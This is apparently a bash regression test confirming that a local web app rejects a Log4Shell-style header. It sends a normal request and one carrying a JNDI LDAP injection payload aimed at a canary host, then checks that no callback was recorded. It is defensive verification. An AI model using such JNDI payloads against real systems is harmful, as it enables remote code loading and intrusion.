#!/usr/bin/env bash
set -euo pipefail
SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
MODULE_DIR="$(cd -- "$SCRIPT_DIR/.." && pwd)"
cd "$MODULE_DIR"
EVENTS="$MODULE_DIR/reports/runtime/ldap-callbacks.jsonl"
mkdir -p "$MODULE_DIR/reports/runtime"
: > "$EVENTS"

printf '[Regression 1/3] A valid API version must still work...\n'
NORMAL_STATUS="$(curl --silent --show-error --output /tmp/log4shell-fixed-normal.txt \
  --write-out '%{http_code}' --max-time 8 \
  -H 'X-Api-Version: 1.2.3' http://127.0.0.1:8082/)"
if [[ "$NORMAL_STATUS" != "200" ]]; then
  printf 'FAIL: expected HTTP 200 for a valid header, got %s\n' "$NORMAL_STATUS" >&2
  exit 1
fi

printf '[Regression 2/3] The Log4Shell-style header must be rejected...\n'
ATTACK_STATUS="$(curl --silent --show-error --output /tmp/log4shell-fixed-attack.txt \
  --write-out '%{http_code}' --max-time 8 \
  -H 'X-Api-Version: ${jndi:ldap://ldap-canary:1389/a}' \
  http://127.0.0.1:8082/ || true)"
if [[ "$ATTACK_STATUS" != "400" ]]; then
  printf 'FAIL: expected HTTP 400 for an invalid header, got %s\n' "$ATTACK_STATUS" >&2
  exit 1
fi

printf '[Regression 3/3] No LDAP callback must be generated...\n'
sleep 1
if [[ -s "$EVENTS" ]]; then
  printf 'FAIL: LDAP callback was recorded for the fixed application:\n' >&2
  cat "$EVENTS" >&2
  exit 1
fi
printf 'PASS: valid request returns 200; malicious header returns 400; no LDAP callback observed.\n'
